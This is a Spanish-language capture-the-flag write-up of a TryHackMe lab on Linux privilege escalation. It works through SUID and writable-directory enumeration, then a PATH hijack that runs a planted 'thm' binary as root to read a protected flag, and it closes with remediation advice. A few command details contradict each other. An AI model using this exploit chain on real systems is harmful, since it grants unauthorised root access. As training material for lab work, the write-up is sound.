# Informe de Práctica — Escalada de Privilegios mediante $PATH

**Fecha:** 2026-12-06
**Objetivo:** Laboratorio TryHackMe — sala *Linux Privilege Escalation* (PATH Hijacking)
**IP:** 10.65.179.54
**Credenciales:** `karen` / `Password1` (usuario de bajo privilegio)
**Alcance:** laboratorio autorizado de TryHackMe
**Metodología:** Política 2 (recon → usuarios → explotación → post → informe)
**Resultado:** ✅ Flag obtenida — `THM-736628929`

**Herramientas usadas:** `ssh`, `sshpass`, `id`, `echo $PATH`, `find` (SUID, escribibles, flags),
`ls`, `file`, `cat`, `export PATH`, `cp`, `chmod`, `printf`.

---

## 1. Resumen ejecutivo

Se identificó un binario con **bit SUID** propiedad de `root` que invoca un comando
externo (`thm`) **sin ruta absoluta**, confiando en la variable de entorno `$PATH`
del usuario. Dado que el usuario tenía permiso de escritura sobre un directorio
no estándar (`/home/murdoch`, permisos `777`), fue posible:

1. Colocar un binario malicioso llamado `thm` en dicha carpeta.
2. Insertar la carpeta al inicio del `$PATH`.
3. Ejecutar el binario SUID, que terminó ejecutando nuestro binario **con
   privilegios de root**.

Con ello se leyó el archivo `/home/matt/flag6.txt`, que no era legible por el
usuario `karen`.

**Flag obtenida: `THM-736628929`**

---

## 2. Fundamento técnico

Linux localiza los ejecutables consultando los directorios listados en la
variable de entorno `PATH`, separados por dos puntos:

```
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

Cuando un programa ejecuta un comando **sin especificar su ruta completa**
(por ejemplo `system("thm")`), el sistema recorre `PATH` de izquierda a derecha
y lanza el primer `thm` que encuentre.

**Regla de seguridad:** un binario con bit SUID ejecuta el comando con los
privilegios de su propietario (en este caso `root`). Si ese binario confía en
`$PATH` controlado por el usuario, cualquier binario colocado en un directorio
del `PATH` se ejecutará como `root`. Esta clase se conoce como
**PATH Hijacking / Untrusted Search Path**.

---

## 3. Metodología

### 3.1 Enumeración inicial

```bash
id
# uid=1001(karen) gid=1001(karen) groups=1001(karen)

echo $PATH
# /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
```

### 3.2 Búsqueda de binarios SUID

```bash
find / -perm -4000 -type f 2>/dev/null
```

Resultado relevante (se descartan los binarios estándar de `snap` y el sistema):

```
/usr/bin/sudo
/usr/bin/passwd
/usr/bin/mount
...
/home/murdoch/test      <-- binario SUID no habitual, propiedad de root
```

`/home/murdoch/test` es un binario **no estándar** y con permiso SUID:
`-rwsr-xr-x 1 root root`.

### 3.3 Localización del flag

```bash
find / -name "flag6*" 2>/dev/null
# /home/matt/flag6.txt
```

Permisos del archivo:

```
-rwx------ 1 ubuntu ubuntu 14 /home/matt/flag6.txt
```

→ No legible por `karen`. Se requiere escalar a `root`.

### 3.4 Identificación de carpetas escribibles

```bash
find / -writable -type d 2>/dev/null | grep -v -E "^/(proc|sys|dev)"
```

```
/run/user/1001
/tmp
/var/tmp
/var/crash
/home/murdoch      <-- carpeta "extraña"
```

**Comprobación de escritura sobre las carpetas del `PATH`:**

```bash
for d in /usr/local/sbin /usr/local/bin /usr/sbin /usr/bin /sbin /bin \
         /usr/games /usr/local/games /snap/bin; do
    [ -w "$d" ] && echo "WRITABLE: $d" || echo "no: $d"
done
```

Todas responden `no` → **ninguna carpeta del `$PATH` es escribible directamente**.

### 3.5 Análisis del binario vulnerable

Ejecutado el binario SUID:

```
$ /home/murdoch/test
sh: 1: thm: not found
```

El binario intenta ejecutar `thm` **sin ruta absoluta**. Junto a él existe
`/home/murdoch/thm.py`:

```python
/usr/bin/python3

import os
import sys

try:
    os.system("thm")
except:
    sys.exit()
```

Esto confirma la vulnerabilidad: la búsqueda de `thm` depende del `$PATH`.

### 3.6 Determinación de la "carpeta extraña"

```
drwxrwxrwx  5 root root  4096  /home/murdoch
```

Directorio de **otro usuario**, propiedad de **root**, con permisos **777**
(todo el mundo puede escribir). Es la carpeta inusual con permiso de escritura
y la base del exploit.

---

## 4. Explotación

### Paso 1 — Crear el binario malicioso en la carpeta escribible

```bash
cp /bin/bash /home/murdoch/thm
chmod +x /home/murdoch/thm
```

### Paso 2 — Insertar la carpeta al inicio del `$PATH`

```bash
export PATH=/home/murdoch:$PATH
```

`/home/murdoch` queda **primero**, por lo que el sistema la consultará antes que
cualquier carpeta del sistema.

### Paso 3 — Ejecutar el binario SUID

```bash
/home/murdoch/test
```

El binario SUID (como `root`) ejecuta `system("thm")`, el shell resuelve `thm`
contra nuestro `$PATH` y lanza `/home/murdoch/thm` **como root**.

### Paso 4 — Obtener el flag

Como el binario no acepta argumentos, se utilizó un script auxiliar que copia el
flag a una carpeta legible:

```bash
printf '#!/bin/sh\ncp /home/matt/flag6.txt /tmp/flag6.out\nchmod 644 /tmp/flag6.out\n' \
  > /home/murdoch/thm
chmod +x /home/murdoch/thm

export PATH=/home/murdoch:$PATH
/home/murdoch/test

cat /tmp/flag6.out
```

**Salida:**

```
THM-736628929
```

---

## 5. Resultado

| Pregunta | Respuesta |
|---|---|
| ¿Qué carpeta extraña tienes permiso de escritura? | **`/home/murdoch`** (permisos `777`) |
| Explotación de la vulnerabilidad `$PATH` | `export PATH=/home/murdoch:$PATH` + binario `thm` malicioso + ejecución de `/home/murdoch/test` (SUID) |
| ¿Contenido de `flag6.txt`? | **`THM-736628929`** |

**Verificación de que la escalada fue real:** el archivo de origen es
`-rwx------ ubuntu ubuntu` y el usuario `karen` no podía leerlo; la copia solo
fue posible porque el proceso corrió como `root`.

---

## 6. Impacto

* **Privilegios:** cualquier usuario local puede obtener ejecución `root`
  instantánea, sin necesidad de contraseña ni de explotar otra falla.
* **Alcance total del sistema:** lectura/escritura de cualquier archivo,
  instalación de *persistentes*, creación de usuarios, evasión de controles.
* **Vector:** configuración incorrecta (binario SUID que invoca comandos sin
  ruta absoluta) + directorio con permisos `777`.

---

## 7. Recomendaciones

1. **No usar el bit SUID** en binarios que no lo requieran; eliminarlo con
   `chmod u-s`.
2. **Nunca invocar comandos externos sin ruta absoluta** en código con
   privilegios: usar `system("/usr/bin/thm")` o, mejor, `execve()` con ruta
   absoluta y lista blanca de ejecutables.
3. **No heredar el `$PATH` del usuario** en procesos privilegiados: fijar un
   `PATH` propio y limpio (p. ej. `/usr/bin:/bin`).
4. **Restringir permisos de directorios:** eliminar el `777` de
   `/home/murdoch` (`chmod 755`).
5. **Auditoría periódica de binarios SUID:**
   `find / -perm -4000 -type f 2>/dev/null`.
6. **Principio de mínimo privilegio** y revisión de propietarios/permisos en
   directorios compartidos (`/home`, `/tmp`, `/var/tmp`).

---

## 8. Anexos — Reproducción rápida

```bash
# 1. Enumeración
find / -perm -4000 -type f 2>/dev/null
find / -writable -type d 2>/dev/null | grep -v -E "^/(proc|sys|dev)"

# 2. Preparación del payload
cp /bin/bash /home/murdoch/thm && chmod +x /home/murdoch/thm

# 3. Ejecución
export PATH=/home/murdoch:$PATH
/home/murdoch/test -p -c "id; cat /home/matt/flag6.txt"

# 4. Limpieza
rm -f /home/murdoch/thm
```

> **Nota:** práctica realizada en máquina de laboratorio autorizada de
> TryHackMe con el usuario de bajo privilegio proporcionado.

---

## 9. Lecciones aprendidas

- Un binario **SUID** que invoca comandos **sin ruta absoluta** = escalada directa a
  root si el usuario controla un directorio consultado por el `$PATH`.
- `find / -writable -type d 2>/dev/null | grep -v -E "^/(proc|sys|dev)"` es el paso
  clave para localizar la carpeta inusual (aquí `/home/murdoch`, `777` y propiedad de root).
- `/tmp` casi nunca está en el `PATH`: hay que añadirla con `export PATH=/tmp:$PATH`.
- Los binarios SUID **no resetean el `$PATH`**: heredan el del usuario.
- Un directorio `777` dentro de `/home` es bandera roja en cualquier auditoría.
- Limpieza: `/tmp` tiene sticky bit, así que un archivo creado por root solo se borra
  siendo root — reutilizar el propio exploit para eliminarlo.

**Writeup:** `intermedio/PATH PrivEsc - Tryhackme.md`
**Cheatsheet:** `Comando Rapido/Sudo y su.md` (sección 6 — Hijack del PATH)
